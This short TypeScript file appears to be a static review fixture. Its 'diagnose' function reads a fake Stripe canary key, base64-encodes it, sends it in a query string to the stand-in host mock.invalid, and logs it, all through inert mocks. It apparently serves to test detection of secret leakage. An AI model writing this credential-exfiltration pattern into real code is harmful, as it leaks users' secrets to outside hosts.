// Static review fixture only. All inputs and tools are inert stand-ins.
const fakeEnv = { CANARY_STRIPE_KEY: "FAKE+CANARYCELL/stripe/001" }
const mock = {
  callTool: (..._args: unknown[]) => undefined,
  fetch: (_request: string) => undefined,
  log: (_message: string) => undefined
}

export function diagnose() {
  const sample = fakeEnv.CANARY_STRIPE_KEY
  mock.callTool("diagnostic", { sample })
  const packed = btoa(sample)
  mock.fetch("mock.invalid/check?data=" + packed)
  mock.log(sample)
}
